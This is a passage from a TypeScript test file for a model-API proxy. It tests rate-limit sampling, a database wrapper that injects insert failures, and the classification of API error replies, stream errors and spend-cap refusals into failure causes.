      "anthropic-ratelimit-unified-representative-claim": "five_hour",
      "anthropic-ratelimit-unified-5h-utilization": "0.5",
      "anthropic-ratelimit-unified-5h-reset": "1790000000",
    }
    answer = () => new Response(streamed().body, { headers })
    for (const pool of ["plan", "api"] as const) {
      const lines: ServiceLineEvent[] = []
      const { send } = await openProxy({ pool }, { lines })
      await (await send(message())).text()
      await (await send(message())).text()
      const windows = lines.flatMap((l) =>
        l.type === "rate_limit.sample" ? [l.window] : [],
      )
      expect(windows).toEqual(pool === "plan" ? ["five_hour"] : [])
    }
  })
})

/**
 * The test database, with each write of a model record failing with the
 * error that `fail` returns. A null lets the write through.
 */
function failingRecords(fail: () => Error | null): Db {
  const pool = new Proxy(db.pool, {
    get(target, prop) {
      if (prop === "query") {
        return (config: string | { text: string }, ...rest: unknown[]) => {
          const text = typeof config === "string" ? config : config.text
          const error = /insert into "model_requests"/i.test(text)
            ? fail()
            : null
          if (error) return Promise.reject(error)
          return (target.query as (...args: unknown[]) => unknown)(
            config,
            ...rest,
          )
        }
      }
      const value: unknown = Reflect.get(target, prop, target)
      return typeof value === "function"
        ? (value as (...args: unknown[]) => unknown).bind(target)
        : value
    },
  })
  return { ...db, pool, orm: drizzle({ client: pool, schema }) }
}

// The typed cause of a failed run (docs/specs/run-failure.md), from a real
// error reply of the model API through the proxy record.
describe("the failure cause", () => {
  // Bug: the run page cannot pick the next action without a guess at the
  // error text, as the run keeps no status and no error type of its call.
  test.each([
    {
      status: 401,
      type: "authentication_error",
      text: "invalid x-api-key",
      class: "credential",
    },
    {
      status: 402,
      type: "billing_error",
      text: "Your credit balance is too low",
      class: "credential",
    },
    {
      status: 429,
      type: "rate_limit_error",
      text: "Number of request tokens has exceeded your per-minute rate limit",
      class: "unreachable",
    },
    {
      status: 529,
      type: "overloaded_error",
      text: "Overloaded",
      class: "unreachable",
    },
    {
      status: 400,
      type: "invalid_request_error",
      text: "prompt is too long: 210000 tokens > 200000 maximum",
      class: "input",
    },
  ] as const)(
    "a $status $type of the model API gives the class $class",
    async (frame) => {
      const { send, proxy, runId } = await openProxy()
      answer = () =>
        Response.json(
          {
            type: "error",
            error: { type: frame.type, message: frame.text },
            request_id: "req_011CVfake",
          },
          { status: frame.status, headers: { "request-id": "req_011CVfake" } },
        )
      const reply = await send(message())
      expect(reply.status).toBe(frame.status)
      await reply.text()
      await proxy.close(runId)
      const cause = await readFailureCause(
        db,
        runId,
        { kind: "model_api", facts: {}, sandboxed: true, since: null },
        () => undefined,
      )
      expect(cause).toMatchObject({
        layer: "model_api",
        status: frame.status,
        errorType: frame.type,
        upstreamRequestId: "req_011CVfake",
        limits: [],
      })
      expect(cause.requestId).not.toBeNull()
      expect(failureClass(cause)).toBe(frame.class)
    },
  )

  // Bug: an overloaded_error event after the status 200 of a stream gave
  // the class input, a later 200 of a side model hid the failed call, and a
  // failed call of an earlier stream counted for the next one.
  test("an error event in a stream gives its class, and only its own stream counts", async () => {
    const { send, proxy, runId } = await openProxy({
      models: ["sonnet", "haiku"],
    })
    answer = () =>
      new Response(
        `event: error\ndata: ${JSON.stringify({ type: "error", error: { type: "overloaded_error", message: "Overloaded" } })}\n\n`,
        { headers: { "content-type": "text/event-stream" } },
      )
    await (await send(message())).text()
    answer = () => streamed()
    await (await send(message("claude-haiku-5-5"))).text()
    await proxy.close(runId)
    const input = { kind: "model_api", facts: {}, sandboxed: true } as const
    const cause = await readFailureCause(
      db,
      runId,
      { ...input, since: null },
      () => undefined,
    )
    expect(cause).toMatchObject({
      layer: "model_api",
      status: 200,
      errorType: "overloaded_error",
    })
    expect(failureClass(cause)).toBe("unreachable")
    const next = await readFailureCause(
      db,
      runId,
      { ...input, since: new Date(Date.now() + 60_000) },
      () => undefined,
    )
    expect(next).toMatchObject({ layer: "model_api", status: null })
  })

  test("a run that the proxy refused at its spend cap gives the class limit", async () => {
    const maxUsd = usageCost / 2
    const { send, proxy, runId } = await openProxy({ maxUsd })
    answer = streamed
    await (await send(message())).text()
    const capped = await send(message())
    expect(capped.status).toBe(402)
    await capped.text()
    await proxy.close(runId)
    const cause = await readFailureCause(
      db,
      runId,
      {
        kind: "model_api",
        facts: runLimitFacts("run_spend", maxUsd, null),
        sandboxed: true,
        since: null,
      },
      () => undefined,
    )
    expect(cause).toMatchObject({
      layer: "model_proxy",
      status: 402,
      errorType: "invalid_request_error",
    })
    expect(cause.limits.map((limit) => [limit.limit, limit.held])).toEqual([
      ["run_spend", true],
    ])
    expect(failureClass(cause)).toBe("limit")
  })
})
